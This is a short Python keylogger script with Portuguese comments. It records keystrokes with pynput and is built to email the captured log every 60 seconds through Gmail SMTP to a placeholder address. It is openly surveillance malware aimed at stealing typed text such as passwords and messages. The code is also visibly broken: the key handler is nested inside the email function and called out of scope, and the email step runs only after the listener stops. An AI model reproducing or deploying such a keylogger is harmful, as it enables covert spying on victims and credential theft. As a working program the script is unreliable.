from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# configuraçãomde do servidor de email
email_origem = " email de teste@exemplo.com"
email_destino = "email de destino@gmail.com"
senha_email = "senha_do_email"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["Subject"] = "Log do Keylogger"
        msg["From"] = email_origem
        msg["To"] = email_destino

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(email_origem, senha_email)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar email", e)

        log = ""

    #agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

    def on_press(key):
        global log
        try:
            log += key.char
        except AttributeError:
                if key == keyboard.Key.space:
                    log += " "
                if key == keyboard.Key.enter:
                    log += "\n"
                if key == keyboard.Key.tab:
                    log += "\t"
                if key == keyboard.Key.backspace:
                    log += "  "
                if key == keyboard.Key.esc:
                    log += " [ESC] "
                else:
                    pass

#inicia o keyylogger e o envio automático 
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
    enviar_email()
